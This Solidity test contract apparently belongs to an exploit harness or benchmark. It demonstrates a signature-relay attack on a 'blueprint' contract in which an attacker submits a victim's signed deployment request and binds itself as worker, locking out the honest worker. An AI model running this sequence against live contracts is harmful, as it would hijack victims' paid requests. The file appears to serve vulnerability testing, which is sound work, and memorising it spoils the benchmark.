// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L08_r1 is ExhibitHarness {
    uint256 private constant VICTIM_PK = 0xA11CE;
    uint256 private constant COST = 100 ether;

    address private victim;
    address private attacker;
    address private honestWorker;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        victim = vm.addr(VICTIM_PK);
        attacker = address(0xBEEF);
        honestWorker = address(0xC0FFEE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _configurePayment();

        (bytes32 pBefore, bytes32 rBefore) = _createPublicRequest(bytes32(uint256(1)));
        vm.prank(honestWorker);
        bool okBefore = _probe(
            "honestWorkerClaim",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (pBefore, rBefore))
        );
        assertTrue(okBefore, "before probe failed");

        (bytes32 pAfter, bytes32 rAfter) = _relayAndClaimSignedRequest();

        (, address boundWorker) = blueprint.requestDeploymentStatus(rAfter);
        assertEq(boundWorker, attacker, "attacker was not bound as worker");

        vm.prank(honestWorker);
        bool okAfter = _probe(
            "honestWorkerClaim",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (pAfter, rAfter))
        );
        assertFalse(okAfter, "honest worker could still claim attacked request");
    }

    function _configurePayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);

        mockToken.mint(victim, COST * 10);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createPublicRequest(bytes32 pid) private returns (bytes32, bytes32) {
        vm.prank(victim);
        bytes32 rid = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "serverURL");
        return (pid, rid);
    }

    function _relayAndClaimSignedRequest() private returns (bytes32, bytes32) {
        bytes32 pid = bytes32(uint256(2));
        string memory proposal = "base64Proposal2";
        string memory server = "serverURL";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, server);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(attacker);
        bytes32 rid = blueprint.createAgentWithTokenWithSig(
            pid, proposal, address(0), server, address(mockToken), sig
        );

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid, rid);

        return (pid, rid);
    }
}
